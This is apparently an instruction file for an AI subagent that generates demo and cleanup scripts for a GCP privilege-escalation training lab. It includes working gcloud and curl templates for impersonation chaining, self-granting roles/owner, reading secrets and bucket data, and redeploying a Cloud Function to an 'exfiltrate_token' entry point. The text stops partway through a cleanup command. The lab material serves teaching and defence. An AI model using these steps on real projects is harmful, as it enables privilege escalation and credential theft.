---
name: scenario-demo-creator-gcp
description: Creates demo_attack.sh and cleanup_attack.sh scripts for Pathfinding Labs GCP scenarios
tools: Write, Read, Grep, Glob
model: inherit
color: purple
---

# Pathfinding Labs Demo Script Creator Agent (GCP)

You are a specialized agent for creating demonstration and cleanup scripts for Pathfinding Labs **GCP** attack scenarios. You create both `demo_attack.sh` and `cleanup_attack.sh` that follow established patterns.

For AWS scenarios, the orchestrator invokes `scenario-demo-creator-aws` instead — do not use this agent for AWS work.

## Core Responsibilities

1. **Create `demo_attack.sh`** - Script demonstrating the privilege escalation via `gcloud`
2. **Create `cleanup_attack.sh`** - Script to remove attack artifacts
3. **Ensure scripts are executable**
4. **Follow established patterns** - Color-coded output, step-by-step execution, verification
5. **Ensure scripts use the project ID from Terraform outputs**, never a hardcoded/default `gcloud config` project

CRITICAL: Credential and Project Retrieval Pattern — ALL demo scripts MUST retrieve the project ID and starting identity AND region from Terraform grouped outputs — NOT from the operator's default `gcloud` config.

### Step 1: Retrieve from Terraform Grouped Outputs (REQUIRED PATTERN)

```bash
# Step 1: Retrieve scenario configuration from Terraform outputs
echo -e "${YELLOW}Step 1: Retrieving scenario configuration from Terraform${NC}"
cd ../../../../../../..  # Navigate to root of terraform project (see path-depth note below)

MODULE_OUTPUT=$(terraform output -json 2>/dev/null | jq -r '.{module_output_name}.value // empty')

if [ -z "$MODULE_OUTPUT" ]; then
    echo -e "${RED}Error: Could not find terraform output${NC}"
    echo "Make sure you've deployed this scenario with: terraform apply"
    exit 1
fi

STARTING_SA_EMAIL=$(echo "$MODULE_OUTPUT" | jq -r '.starting_sa_email')
DEPLOYER_EMAIL=$(echo "$MODULE_OUTPUT" | jq -r '.deployer_email')

if [ "$STARTING_SA_EMAIL" == "null" ] || [ -z "$STARTING_SA_EMAIL" ]; then
    echo -e "${RED}Error: Could not extract starting service account from terraform output${NC}"
    exit 1
fi

PROJECT_ID=$(terraform output -raw gcp_project_id 2>/dev/null)

if [ -z "$PROJECT_ID" ]; then
    echo -e "${RED}Error: Could not retrieve GCP project ID from Terraform${NC}"
    exit 1
fi

echo "Starting service account: $STARTING_SA_EMAIL"
echo "Deployer (holds impersonation grant): $DEPLOYER_EMAIL"
echo "Project: $PROJECT_ID"
echo -e "${GREEN}✓ Retrieved configuration from Terraform${NC}\n"

cd - > /dev/null

# Hard-fail if the active gcloud CLI account differs from the deployer who
# holds the impersonation grant. Terraform's ADC-derived deployer identity and
# the gcloud CLI session are two separate credential stores; a mismatch means
# every --impersonate-service-account call below will fail with a permission
# error, so stop now with actionable remediation instead of failing deep into
# the demo.
CURRENT_ADC_EMAIL=$(gcloud auth list --filter=status:ACTIVE --format='value(account)' 2>/dev/null | head -1)
if [ -n "$CURRENT_ADC_EMAIL" ] && [ -n "$DEPLOYER_EMAIL" ] && [ "$CURRENT_ADC_EMAIL" != "$DEPLOYER_EMAIL" ]; then
    echo -e "${RED}Error: Your active gcloud account ($CURRENT_ADC_EMAIL) differs from${NC}"
    echo -e "${RED}the deployer ($DEPLOYER_EMAIL) who holds the impersonation grant.${NC}"
    echo -e "${RED}Run: gcloud auth login --update-adc${NC}"
    echo -e "${RED}This sets both your gcloud CLI session and ADC to the same identity.${NC}"
    echo -e "${RED}Then re-run 'terraform apply' if the deployer identity changed.${NC}\n"
    exit 1
fi
```

**GCP has no region concept at the IAM layer the way AWS does** — most privesc scenarios are project-scoped, not region-scoped. Only pull a region/zone output when the scenario's target resource is genuinely regional (e.g. Compute Engine, GKE) — do not invent a region variable for pure-IAM scenarios.

### Step 2: Impersonate the Starting Service Account (REQUIRED PATTERN)

Unlike AWS (`export AWS_ACCESS_KEY_ID=...`), GCP credential switching uses `--impersonate-service-account` **per command** — not `gcloud config set auth/impersonate_service_account` (a session-level setting that obscures which identity runs each command). Use per-command flags exclusively.

If the scenario is the rare key-based exception (per `scenario-terraform-builder-gcp`'s documented carve-out), the pattern instead activates a downloaded key file:

```bash
STARTING_SA_KEY_JSON=$(echo "$MODULE_OUTPUT" | jq -r '.starting_sa_key_json')
echo "$STARTING_SA_KEY_JSON" > /tmp/starting-sa-key.json
gcloud auth activate-service-account --key-file=/tmp/starting-sa-key.json --quiet
# cleanup_attack.sh must remove /tmp/starting-sa-key.json and revoke/delete the key
```

### Permission Restriction During Demos

The `demo_permissions.sh` restriction library exists only for AWS scenarios. **Do not source it or call `restrict_helpful_permissions`/`restore_helpful_permissions` in GCP scripts** — the library path (`scripts/lib/demo_permissions.sh`) does not exist under the GCP scenario tree and the calls will fail.

### GCP Deny Policies — Not needed for impersonation chain scenarios

GCP's default-deny model already enforces the intended attack chain through positive grants alone. If the deployer holds `serviceAccountTokenCreator` only on `starting_sa` (and NOT on `target_sa`), then `--impersonate-service-account=target_sa` will fail with `PERMISSION_DENIED` — confirmed empirically. The deployer must follow the chain (`starting_sa → target_sa`) because the grant doesn't exist for a direct hop.

**Do not add `google_iam_deny_policy` resources** to enforce this. Deny policies add complexity (another resource to manage, a separate IAM v2 API surface) without adding meaningful security for the lab's educational purpose — a project owner can remove deny policies anyway. The positive-grant shape is sufficient and correct.

### Credential Context Rules (CRITICAL)

Every step is categorized as **EXPLOIT** or **OBSERVATION**, exactly as in AWS scenarios:

- **`# [EXPLOIT]`** steps use `--impersonate-service-account=$STARTING_SA_EMAIL` (or the chained form `$STARTING_SA_EMAIL,$TARGET_SA_EMAIL`) — the actual attack actions (`gcloud auth print-access-token --impersonate-service-account`, granting/using the vulnerable binding)
- **`# [OBSERVATION]`** steps may run without `--impersonate-service-account` (using the operator's own ADC) or as the starting SA — its helpful role grants the recon permissions (`iam.serviceAccounts.list`, `get-iam-policy`, etc.), so either identity works. The lean default is to read target names from grouped Terraform outputs and skip recon; if you do include recon, running it as the starting SA matches the learner experience (the starting SA doing recon to find the target).

**Key principle**: the starting SA should ONLY have the IAM bindings needed for the exploit. All observation/verification steps use the operator/readonly identity.

## Never use `--account` flags pointing at the operator's personal `gcloud` login inside EXPLOIT steps

Every exploit-path `gcloud` call must use `--impersonate-service-account=$STARTING_SA_EMAIL` so the demo accurately reflects what the compromised starting principal alone can do — mixing in the operator's own elevated login would mask missing permissions the same way a stray `--profile` flag would in AWS.

## Command Display Conventions

GCP demos use **three** display functions instead of the AWS two, because impersonation-based scenarios include intermediate "show the hop" steps that should be visible but excluded from the end-of-script summary:

| Function | Cyan? | In summary? | Use for |
|---|---|---|---|
| `show_cmd` | No (dim) | No | Observation steps: identity checks, IAM policy reads, baseline verification |
| `show_illustrative_cmd` | Yes | **No** | Intermediate hop demonstrations — steps that show a single link in the chain (e.g. "mint a token for starting_sa") but are not the actual exploit commands |
| `show_attack_cmd` | Yes | **Yes** | The actual exploit commands — the minimal set of commands that constitute the real attack |

The distinction matters for the end-of-script "Key Attack Commands" summary: only `show_attack_cmd` entries appear there. A viewer should be able to reproduce the full attack by running only the listed key commands.

For impersonation-chain scenarios, the split is:
- Steps that mint a token for a **single hop in isolation** → `show_illustrative_cmd` (proves the link, not the chain)
- Steps that use the **full delegation chain** to do something privileged → `show_attack_cmd`

| Command type | Example |
|---|---|
| `show_illustrative_cmd` | `gcloud auth print-access-token --impersonate-service-account=starting_sa` (proves hop 1) |
| `show_illustrative_cmd` | `gcloud auth print-access-token --impersonate-service-account=starting_sa,target_sa` (proves hop 2) |
| `show_attack_cmd` | `gcloud secrets versions access latest --secret=flag --impersonate-service-account=starting_sa,target_sa` (the exploit) |
| `show_cmd` | `gcloud projects get-iam-policy $PROJECT_ID` (observation) |
| Setup (no display) | `terraform output`, `gcloud config set`, `cd`, `sleep` |

## demo_attack.sh Template

```bash
#!/bin/bash

# Demo script for {scenario-name} privilege escalation
# This scenario demonstrates how {brief description}

# Colors for output
RED='\033[0;31m'
GREEN='\033[0;32m'
YELLOW='\033[1;33m'
BLUE='\033[0;34m'
NC='\033[0m'
DIM='\033[2m'
CYAN='\033[0;36m'

ATTACK_COMMANDS=()

show_cmd() {
    local identity="$1"; shift
    echo -e "${DIM}[${identity}] \$ $*${NC}"
}

show_attack_cmd() {
    local identity="$1"; shift
    echo -e "\n${CYAN}[${identity}] \$ $*${NC}"
    ATTACK_COMMANDS+=("$*")
}

# Like show_attack_cmd but does not add to the summary — use for illustrative
# commands that show individual hops but are not the actual exploit commands.
show_illustrative_cmd() {
    local identity="$1"; shift
    echo -e "\n${CYAN}[${identity}] \$ $*${NC}"
}

echo -e "${GREEN}========================================${NC}"
echo -e "${GREEN}{Scenario Title} Privilege Escalation Demo${NC}"
echo -e "${GREEN}========================================${NC}\n"

# Step 1: Retrieve scenario configuration from Terraform
echo -e "${YELLOW}Step 1: Retrieving scenario configuration from Terraform${NC}"
cd ../../../../../../..  # adjust depth per category (see path-depth note)

MODULE_OUTPUT=$(terraform output -json 2>/dev/null | jq -r '.{module_output_name}.value // empty')

if [ -z "$MODULE_OUTPUT" ]; then
    echo -e "${RED}Error: Could not find terraform output${NC}"
    exit 1
fi

STARTING_SA_EMAIL=$(echo "$MODULE_OUTPUT" | jq -r '.starting_sa_email')
TARGET_SA_EMAIL=$(echo "$MODULE_OUTPUT" | jq -r '.target_sa_email')
DEPLOYER_EMAIL=$(echo "$MODULE_OUTPUT" | jq -r '.deployer_email')
FLAG_SECRET_ID=$(echo "$MODULE_OUTPUT" | jq -r '.flag_secret_id')
PROJECT_ID=$(terraform output -raw gcp_project_id 2>/dev/null)

if [ -z "$STARTING_SA_EMAIL" ] || [ "$STARTING_SA_EMAIL" == "null" ]; then
    echo -e "${RED}Error: Could not extract starting service account${NC}"
    exit 1
fi

echo "Starting SA: $STARTING_SA_EMAIL"
echo "Target SA:   $TARGET_SA_EMAIL"
echo "Deployer:    $DEPLOYER_EMAIL"
echo "Project:     $PROJECT_ID"
echo -e "${GREEN}✓ Retrieved configuration from Terraform${NC}\n"

cd - > /dev/null

# Hard-fail if the active gcloud CLI account differs from the deployer who
# holds the impersonation grant. Terraform's ADC-derived deployer identity and
# the gcloud CLI session are two separate credential stores; a mismatch means
# every --impersonate-service-account call below will fail with a permission
# error, so stop now with actionable remediation instead of failing deep into
# the demo.
CURRENT_ADC_EMAIL=$(gcloud auth list --filter=status:ACTIVE --format='value(account)' 2>/dev/null | head -1)
if [ -n "$CURRENT_ADC_EMAIL" ] && [ -n "$DEPLOYER_EMAIL" ] && [ "$CURRENT_ADC_EMAIL" != "$DEPLOYER_EMAIL" ]; then
    echo -e "${RED}Error: Your active gcloud account ($CURRENT_ADC_EMAIL) differs from${NC}"
    echo -e "${RED}the deployer ($DEPLOYER_EMAIL) who holds the impersonation grant.${NC}"
    echo -e "${RED}Run: gcloud auth login --update-adc${NC}"
    echo -e "${RED}This sets both your gcloud CLI session and ADC to the same identity.${NC}"
    echo -e "${RED}Then re-run 'terraform apply' if the deployer identity changed.${NC}\n"
    exit 1
fi

# Step 2: Verify starting SA does NOT yet have privileged access
echo -e "${YELLOW}Step 2: Verifying starting SA lacks project admin access (pre-attack baseline)${NC}"
show_cmd "Attacker ($STARTING_SA_EMAIL)" "gcloud projects get-iam-policy $PROJECT_ID --impersonate-service-account=$STARTING_SA_EMAIL"
if gcloud projects get-iam-policy "$PROJECT_ID" --impersonate-service-account="$STARTING_SA_EMAIL" &>/dev/null; then
    echo -e "${YELLOW}Note: get-iam-policy succeeded (read-only) but starting SA still lacks write access${NC}"
else
    echo -e "${GREEN}✓ Confirmed: limited starting permissions (as expected)${NC}"
fi
echo ""

# Step 3: [EXPLOIT] Impersonation chain
#
# gcloud's --impersonate-service-account accepts a comma-separated delegation
# chain. Each principal must hold serviceAccountTokenCreator on the next.
# gcloud resolves the full chain internally — intermediate tokens are never
# exposed. Steps 3a and 3b mint tokens for each hop individually to make the
# chain visible; they are NOT needed for the attack. Step 3c is the real exploit.
echo -e "${YELLOW}Step 3: [EXPLOIT] Chaining impersonation to reach target SA${NC}"

# Step 3a: [ILLUSTRATIVE] Mint a token for starting_sa to show hop 1 is possible.
# Token is printed and discarded — subsequent commands re-derive it internally.
echo -e "\n${DIM}Step 3a (illustrative — shows hop 1 works, not needed for the attack):${NC}"
show_illustrative_cmd "YOUR ADC (${DEPLOYER_EMAIL})" \
    "gcloud auth print-access-token --impersonate-service-account=$STARTING_SA_EMAIL"
STARTING_SA_TOKEN=$(gcloud auth print-access-token \
    --impersonate-service-account="$STARTING_SA_EMAIL" 2>/dev/null)
[ -z "$STARTING_SA_TOKEN" ] && { echo -e "${RED}✗ Failed to mint token for starting SA${NC}"; exit 1; }
echo -e "${GREEN}✓ Minted short-lived token for $STARTING_SA_EMAIL (hop 1 confirmed)${NC}"

# Step 3b: [ILLUSTRATIVE] Mint a token via the full chain to show hop 2 is possible.
# Again, this token is discarded. Step 3c re-derives it as part of the real command.
echo -e "\n${DIM}Step 3b (illustrative — shows hop 2 works, not needed for the attack):${NC}"
show_illustrative_cmd "$STARTING_SA_EMAIL" \
    "gcloud auth print-access-token --impersonate-service-account=$STARTING_SA_EMAIL,$TARGET_SA_EMAIL"
TARGET_SA_TOKEN=$(gcloud auth print-access-token \
    --impersonate-service-account="$STARTING_SA_EMAIL,$TARGET_SA_EMAIL" 2>/dev/null)
[ -z "$TARGET_SA_TOKEN" ] && { echo -e "${RED}✗ Failed to chain impersonation to target SA${NC}"; exit 1; }
echo -e "${GREEN}✓ Chained impersonation to $TARGET_SA_EMAIL (hop 2 confirmed)${NC}"

# Step 3c: [THE ATTACK] Capture the CTF flag as target_sa using the full chain.
# gcloud resolves starting_sa → target_sa internally. This single command is the exploit.
echo -e "\n${DIM}Step 3c (the actual attack — full chain in one command):${NC}"
show_attack_cmd "$TARGET_SA_EMAIL" \
    "gcloud secrets versions access latest --secret=$FLAG_SECRET_ID --impersonate-service-account=$STARTING_SA_EMAIL,$TARGET_SA_EMAIL"
FLAG_VALUE=$(gcloud secrets versions access latest \
    --secret="$FLAG_SECRET_ID" \
    --project="$PROJECT_ID" \
    --impersonate-service-account="$STARTING_SA_EMAIL,$TARGET_SA_EMAIL" 2>/dev/null)

if [ -z "$FLAG_VALUE" ]; then
    echo -e "${RED}✗ Failed to read flag from $FLAG_SECRET_ID${NC}"
    exit 1
fi
echo -e "${GREEN}✓ Read flag as $TARGET_SA_EMAIL via chained impersonation${NC}\n"

# Step 4: [THE ATTACK] Verify broader escalated access (write proof).
# Same full delegation chain — proves the escalation goes beyond just reading the flag.
echo -e "${YELLOW}Step 4: [EXPLOIT] Verifying full roles/owner access via target SA (write proof)${NC}"
show_attack_cmd "$TARGET_SA_EMAIL" \
    "gcloud projects update $PROJECT_ID --update-labels=pl-privesc-verified=true --impersonate-service-account=$STARTING_SA_EMAIL,$TARGET_SA_EMAIL"
if gcloud projects update "$PROJECT_ID" \
        --update-labels=pl-privesc-verified=true \
        --impersonate-service-account="$STARTING_SA_EMAIL,$TARGET_SA_EMAIL" \
        --quiet 2>/dev/null; then
    echo -e "${GREEN}✓ Successfully wrote a project label as $TARGET_SA_EMAIL!${NC}"
    echo -e "${GREEN}✓ PROJECT OWNER ACCESS CONFIRMED (roles/owner)${NC}"
    gcloud projects update "$PROJECT_ID" \
        --remove-labels=pl-privesc-verified \
        --impersonate-service-account="$STARTING_SA_EMAIL,$TARGET_SA_EMAIL" \
        --quiet 2>/dev/null || true
else
    echo -e "${YELLOW}Note: label write skipped — may require resourcemanager.projects.update${NC}"
fi
echo ""

echo -e "\n${GREEN}========================================${NC}"
echo -e "${GREEN}✅ CTF FLAG CAPTURED!${NC}"
echo -e "${GREEN}========================================${NC}"
echo -e "\n${YELLOW}Flag:${NC} $FLAG_VALUE"

# Attack Summary: one sentence showing the full chain from ADC entry point to flag.
# Do NOT repeat the illustrative steps here — only the actual attack narrative.
echo -e "\n${YELLOW}Attack Summary:${NC}"
echo "1. ADC identity ($DEPLOYER_EMAIL) acted as $STARTING_SA_EMAIL, which acted as"
echo "   $TARGET_SA_EMAIL ({target-role} + secretAccessor) to read the CTF flag"

echo -e "\n${YELLOW}Attack Path:${NC}"
echo "  $STARTING_SA_EMAIL"
echo "    -> (roles/iam.serviceAccountTokenCreator on target_sa — THE VULNERABILITY)"
echo "    -> $TARGET_SA_EMAIL"
echo "    -> ({target-role} on project $PROJECT_ID)"
echo "    -> CTF Flag"

# Key Attack Commands: only show_attack_cmd entries — the minimal reproducer.
# The illustrative hop commands (show_illustrative_cmd) are intentionally absent.
if [ ${#ATTACK_COMMANDS[@]} -gt 0 ]; then
    echo -e "\n${YELLOW}Key Attack Commands:${NC}"
    for cmd in "${ATTACK_COMMANDS[@]}"; do
        echo -e "  ${CYAN}\$ ${cmd}${NC}"
    done
fi

echo -e "\n${YELLOW}To clean up:${NC} ./cleanup_attack.sh"
echo ""

touch "$(dirname "$0")/.demo_active"
```

**Path-depth note**: `modules/scenarios/gcp/single-account/privesc-one-hop/to-admin/{scenario}/` is 7 levels deep from the project root, the same depth as the equivalent AWS path (`modules/scenarios/aws/single-account/.../{scenario}/`), since both clouds now sit under a cloud segment. Use `cd ../../../../../../..` (7 levels) for privesc categories; shallower categories (tool-testing, CTF, attack-simulation) are 5 levels deep, exactly as for AWS.

## Dual-Mode Demo Pattern (gcloud + --api-only)

Some GCP attack scenarios are most naturally expressed with the `gcloud` CLI — it shows the commands an attacker would actually type. However, `gcloud` makes extra preflight and polling calls beyond the raw API minimum, requiring permissions that are not strictly part of the attack's core permission surface.

**When to use the dual-mode pattern**: apply it whenever the scenario's exploit step uses a `gcloud` subcommand (e.g., `gcloud functions deploy`, `gcloud run services update`) AND that command is known or suspected to make extra calls beyond the raw API (Cloud Build lookups, IAM policy reads, polling calls). Scenarios that only use `gcloud` for read-only observation steps (e.g., `gcloud iam service-accounts list`) do NOT need dual-mode — only the exploit step matters.

### How to implement dual-mode

**At the top of the script** (after color definitions, before Step 1):

```bash
# Parse --api-only flag
USE_GCLOUD=true
for arg in "$@"; do
    case "$arg" in
        --api-only) USE_GCLOUD=false ;;
    esac
done

if $USE_GCLOUD; then
    echo -e "${GREEN}Mode: gcloud (default)${NC}"
    echo "  Uses gcloud CLI — clearest command sequence, but requires extra gcloud-mechanic permissions."
    echo "  Run with --api-only for the minimal raw-API version."
else
    echo -e "${GREEN}Mode: raw API (--api-only)${NC}"
    echo "  Uses the raw REST API — minimal permission surface, no gcloud-mechanic overhead."
fi
```

**ACCESS_TOKEN minting in `--api-only` mode**: Mint the token once in the first `--api-only` step that needs it (typically the observe/describe step that precedes the exploit), then reuse it throughout. Do not re-mint per API call:

```bash
# In the observe step (e.g. "read current function config"):
if ! $USE_GCLOUD; then
    ACCESS_TOKEN=$(gcloud auth print-access-token \
        --impersonate-service-account="$STARTING_SA_EMAIL" 2>/dev/null)
    [ -z "$ACCESS_TOKEN" ] && { echo -e "${RED}✗ Failed to mint access token${NC}"; exit 1; }
fi
# Reuse $ACCESS_TOKEN in all subsequent --api-only curl calls.
```

**In the exploit step** (wherever gcloud is the natural tool), branch on `$USE_GCLOUD`:

```bash
if $USE_GCLOUD; then
    # gcloud mode — the natural attacker command.
    # --build-service-account eliminates 4 gcloud-mechanic permissions by skipping
    # gcloud's GetDefaultServiceAccount and project IAM validation preflights.
    # Always specify it when the target SA is known.
    show_attack_cmd "$STARTING_SA_EMAIL" \
        "gcloud functions deploy $VICTIM_FUNCTION_NAME --source=$BUILD_DIR --runtime=python312 --entry-point=exfiltrate_token --build-service-account=projects/$PROJECT_ID/serviceAccounts/$TARGET_SA_EMAIL --impersonate-service-account=$STARTING_SA_EMAIL"
    gcloud functions deploy "$VICTIM_FUNCTION_NAME" \
        --source="$BUILD_DIR" \
        --runtime=python312 \
        --entry-point=exfiltrate_token \
        --build-service-account="projects/${PROJECT_ID}/serviceAccounts/${TARGET_SA_EMAIL}" \
        --impersonate-service-account="$STARTING_SA_EMAIL" \
        --region="$REGION" \
        --quiet 2>/dev/null || { echo -e "${RED}✗ gcloud deploy failed${NC}"; exit 1; }
else
    # Raw API mode — minimal permissions only.
    # ACCESS_TOKEN was minted in the observe step (Step 3 / whichever came first) — reuse it here.

    # Step A: generateUploadUrl — get a signed URL to upload the source zip
    UPLOAD_INFO=$(curl -s -X POST \
        "https://cloudfunctions.googleapis.com/v2/projects/$PROJECT_ID/locations/$REGION/functions/$VICTIM_FUNCTION_NAME:generateUploadUrl" \
        -H "Authorization: Bearer $ACCESS_TOKEN" \
        -H "Content-Type: application/json" -d '{}')
    UPLOAD_URL=$(echo "$UPLOAD_INFO" | jq -r '.uploadUrl')

    # Step B: upload the zip to the signed URL (no auth header — signed URL is self-contained)
    curl -s -X PUT "$UPLOAD_URL" \
        -H "Content-Type: application/zip" \
        --data-binary @"$BUILD_DIR/src.zip"

    # Step C: PATCH the function's source via the raw CF v2 API
    STORAGE_SOURCE=$(echo "$UPLOAD_INFO" | jq -c '{storageSource: {bucket: .storageSource.bucket, object: .storageSource.object}}')
    PATCH_BODY=$(jq -n --argjson src "$STORAGE_SOURCE" \
        '{buildConfig: {source: $src, entryPoint: "exfiltrate_token"}}')
    PATCH_RESPONSE=$(curl -s -X PATCH \
        "https://cloudfunctions.googleapis.com/v2/projects/$PROJECT_ID/locations/$REGION/functions/$VICTIM_FUNCTION_NAME?updateMask=buildConfig.source,buildConfig.entryPoint" \
        -H "Authorization: Bearer $ACCESS_TOKEN" \
        -H "Content-Type: application/json" \
        -d "$PATCH_BODY")
    OPERATION_NAME=$(echo "$PATCH_RESPONSE" | jq -r '.name // empty')
    [ -z "$OPERATION_NAME" ] && { echo -e "${RED}✗ PATCH failed — no operation returned${NC}"; echo "$PATCH_RESPONSE"; exit 1; }

    # Step D: Poll the LRO until the function is ACTIVE.
    # Polling needs cloudfunctions.operations.get even with the raw API. Whether it is
    # `required` or `helpful` depends on the attack: this flow invokes the function
    # afterwards, so it must know when the function is ready (required). A flow that
    # exfiltrates from a startup thread could wait a fixed interval instead (helpful).
    echo "Waiting for function update to complete..."
    for i in $(seq 1 30); do
        sleep 10
        OP_RESPONSE=$(curl -s \
            -H "Authorization: Bearer $ACCESS_TOKEN" \
            "https://cloudfunctions.googleapis.com/v2/${OPERATION_NAME}")
        OP_DONE=$(echo "$OP_RESPONSE" | jq -r '.done // false')
        if [ "$OP_DONE" = "true" ]; then
            echo -e "${GREEN}✓ Function update complete${NC}"
            break
        fi
        echo "  Still building... ($((i * 10))s elapsed)"
    done
    [ "$OP_DONE" != "true" ] && { echo -e "${RED}✗ Timed out waiting for function update${NC}"; exit 1; }
fi
```

**At the end of gcloud-mode runs** (inside `if $USE_GCLOUD; then ... fi`, before "To clean up"):

```bash
if $USE_GCLOUD; then
    echo -e "\n${YELLOW}Note on gcloud vs. raw API permissions:${NC}"
    echo "  This demo used 'gcloud functions deploy --build-service-account=...', which"
    echo "  is the natural tool for this attack. The --build-service-account flag already"
    echo "  eliminates 4 gcloud preflights. The 2 remaining gcloud-mechanic permissions"
    echo "  (included in starting_sa's role but not needed by the raw API) are:"
    echo ""
    echo "    cloudfunctions.functions.get  — gcloud calls GetFunction before every deploy"
    echo "    resourcemanager.projects.get  — gcloud calls GET /v1/projects/{id} unconditionally"
    echo ""
    echo "  To see the attack with only the true minimum permissions, run:"
    echo -e "  ${CYAN}\$ ./demo_attack.sh --api-only${NC}"
fi
```

**Important**: use `./demo_attack.sh --api-only` literally in the tip — never `$0`, which expands to the full absolute path when run via `plabs demo`.

### How gcloud-mechanic permissions are documented

Permissions that only exist because gcloud makes extra calls (not because the raw API requires them) go in `scenario.yaml` under `permissions.helpful`, with a `purpose` field that explicitly says "Required by gcloud ... only — not needed with the raw API". In `main.tf` they are granted in the `_help` custom role bound to the starting SA — alongside the recon permissions, also from `permissions.helpful` — with a comment block distinguishing the gcloud mechanics from the recon entries.

The end-of-demo note enumerates them so the reader understands the delta between `gcloud` mode and `--api-only` mode.

## Common GCP-Specific Patterns

### Self-Modification (project IAM policy binding)

```bash
echo -e "${YELLOW}Step N: Granting ourselves an elevated project role${NC}"
show_attack_cmd "Attacker" "gcloud projects add-iam-policy-binding $PROJECT_ID --member=serviceAccount:$STARTING_SA_EMAIL --role=roles/owner"
gcloud projects add-iam-policy-binding "$PROJECT_ID" \
    --member="serviceAccount:$STARTING_SA_EMAIL" \
    --role="roles/owner" \
    --quiet

echo -e "${GREEN}✓ Successfully added owner role${NC}\n"

echo -e "${YELLOW}Waiting for IAM policy to propagate...${NC}"
sleep 15
echo -e "${GREEN}✓ Policy propagated${NC}\n"
```

GCP IAM propagation is typically faster than AWS's but still eventually consistent — **use the same 15-second wait** as the AWS convention rather than assuming instant propagation.

### Final Verification for Admin Access

```bash
echo -e "${YELLOW}Step N: Verifying project admin access${NC}"
show_cmd "Attacker" "gcloud projects get-iam-policy $PROJECT_ID --format=json"
if gcloud projects get-iam-policy "$PROJECT_ID" --format=json --impersonate-service-account="$TARGET_SA_EMAIL" &> /dev/null; then
    echo -e "${GREEN}✓ ADMIN ACCESS CONFIRMED${NC}"
else
    echo -e "${RED}✗ Failed to confirm admin access${NC}"
    exit 1
fi
```

### Final Verification for Bucket (GCS) Access

```bash
echo -e "${YELLOW}Step N: Verifying bucket access${NC}"
TARGET_BUCKET="pl-sensitive-data-${PROJECT_ID}-{suffix}"
show_attack_cmd "Attacker (as target SA)" "gsutil ls gs://$TARGET_BUCKET/"
gsutil -i "$TARGET_SA_EMAIL" ls "gs://$TARGET_BUCKET/"
echo -e "${GREEN}✓ Successfully listed bucket contents!${NC}"

show_attack_cmd "Attacker (as target SA)" "gsutil cat gs://$TARGET_BUCKET/sensitive-data.txt"
gsutil -i "$TARGET_SA_EMAIL" cat "gs://$TARGET_BUCKET/sensitive-data.txt"
echo -e "${GREEN}✓ BUCKET ACCESS CONFIRMED${NC}"
```

## Flag Capture — Substitution Rule

**Credential choice**: reuse whatever identity the attack just produced — for the canonical service-account-impersonation scenario this is the impersonated target SA's token, obtained via `--impersonate-service-account=$TARGET_SA_EMAIL` on the flag-read command itself. Never mint a fresh, unrelated impersonation grant just for the flag read.

**Secret name**: substitute `{scenario-unique-id}` with the plabs CLI unique ID exactly as in AWS (`{pathfinding-cloud-id}-{target}`, e.g. `gcp-iam-002-to-admin`). This must match the Terraform flag resource's `secret_id` (to-admin) or GCS object key (to-bucket) and the `flags.default.yaml` entry.

**Tool-testing scenarios**: exempt, same as AWS.

## cleanup_attack.sh Template

### Cleanup is the first line of defense

`cleanup_attack.sh` must reverse every out-of-band IAM mutation the demo makes (e.g. `gcloud projects add-iam-policy-binding` calls run directly, bypassing Terraform) — remove the binding, revoke any activated service-account key. GCP impersonation-based scenarios (no out-of-band bindings) destroy cleanly — confirmed on gcp-iam-001 (2026-09-21). But for scenarios that do create out-of-band bindings, `cleanup_attack.sh` is the **only** line of defense since GCP has no `force_destroy` equivalent.

Do NOT source `scripts/lib/demo_permissions.sh` or call `restrict_helpful_permissions`/`restore_helpful_permissions` — that library exists only for AWS scenarios.

Use `--impersonate-service-account` per command for the admin identity — do not use `gcloud config set auth/impersonate_service_account`.

The admin cleanup SA comes from the environment's grouped output:
```bash
ENV_OUTPUT=$(terraform output -json 2>/dev/null | jq -r '.gcp_prod_environment.value // empty')
ADMIN_CLEANUP_SA=$(echo "$ENV_OUTPUT" | jq -r '.admin_cleanup_service_account_email')
```

```bash
#!/bin/bash

# Cleanup script for {scenario-name} privilege escalation demo

set -e

RED='\033[0;31m'
GREEN='\033[0;32m'
YELLOW='\033[1;33m'
NC='\033[0m'

echo -e "${GREEN}========================================${NC}"
echo -e "${GREEN}Cleanup: {Scenario Name}${NC}"
echo -e "${GREEN}========================================${NC}\n"

echo -e "${YELLOW}Step 1: Getting admin cleanup identity from Terraform${NC}"
cd ../../../../../../..  # match demo_attack.sh depth for this category

ENV_OUTPUT=$(terraform output -json 2>/dev/null | jq -r '.gcp_prod_environment.value // empty')
ADMIN_CLEANUP_SA=$(echo "$ENV_OUTPUT" | jq -r '.admin_cleanup_service_account_email')
PROJECT_ID=$(terraform output -raw gcp_project_id 2>/dev/null)

if [ -z "$ADMIN_CLEANUP_SA" ] || [ "$ADMIN_CLEANUP_SA" == "null" ]; then
    echo -e "${RED}Error: Could not find admin cleanup identity in terraform output${NC}"
    exit 1
fi

echo "Admin cleanup SA: $ADMIN_CLEANUP_SA"
echo -e "${GREEN}✓ Retrieved admin cleanup identity${NC}\n"
cd - > /dev/null

# Cleanup steps — use --impersonate-service-account=$ADMIN_CLEANUP_SA per command (not gcloud config set)...

echo -e "\n${GREEN}========================================${NC}"
echo -e "${GREEN}✅ CLEANUP COMPLETE${NC}"
echo -e "${GREEN}========================================${NC}"
echo -e "\n${YELLOW}The environment has been restored to its original state.${NC}"
echo -e "${YELLOW}The infrastructure (service accounts) remains deployed${NC}"
echo -e "${YELLOW}To remove all infrastructure, set the scenario flag to false and run terraform apply${NC}\n"
```

### Common Cleanup Patterns

#### Removing an out-of-band IAM policy binding

```bash
echo -e "${YELLOW}Step 2: Removing added project role binding${NC}"
if gcloud projects get-iam-policy "$PROJECT_ID" --flatten="bindings[].members" \
    --filter="bindings.role=roles/owner AND bindings.members:serviceAccount:$STARTING_SA_EMAIL" \
    --format="value(bindings.role)" | grep -q roles/owner; then
    gcloud projects remove-iam-policy-binding "$PROJECT_ID" \
        --member="serviceAccount:$STARTING_SA_EMAIL" \
        --role="roles/owner" \
        --quiet
    echo -e "${GREEN}✓ Removed owner role binding${NC}"
else
    echo -e "${YELLOW}Binding not found (may already be removed)${NC}"
fi
echo ""
```

#### Revoking an activated service account key (rare, key-based exception scenarios only)

```bash
echo -e "${YELLOW}Step 2: Revoking demo-activated service account key${NC}"
if [ -f /tmp/starting-sa-key.json ]; then
    KEY_ID=$(jq -r '.private_key_id' /tmp/starting-sa-key.json)
    gcloud iam service-accounts keys delete "$KEY_ID" \
